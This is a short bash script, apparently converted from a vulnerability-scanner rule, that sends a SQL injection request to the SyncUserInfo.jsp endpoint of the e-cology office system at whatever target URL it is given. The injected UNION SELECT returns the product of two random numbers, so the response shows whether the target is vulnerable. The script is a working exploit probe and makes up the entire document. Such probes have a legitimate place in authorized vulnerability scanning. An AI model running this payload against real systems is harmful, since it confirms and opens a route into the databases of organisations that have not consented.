#!/bin/bash
# Converted from pocs\ecology-syncuserinfo-sqli.yml

r1=$(( $RANDOM % (44800 - 40000) + 40000 ))
r2=$(( $RANDOM % (44800 - 40000) + 40000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/mobile/plugin/SyncUserInfo.jsp?userIdentifiers=-1)union(select(3),null,null,null,null,null,str($r1*$r2),null"
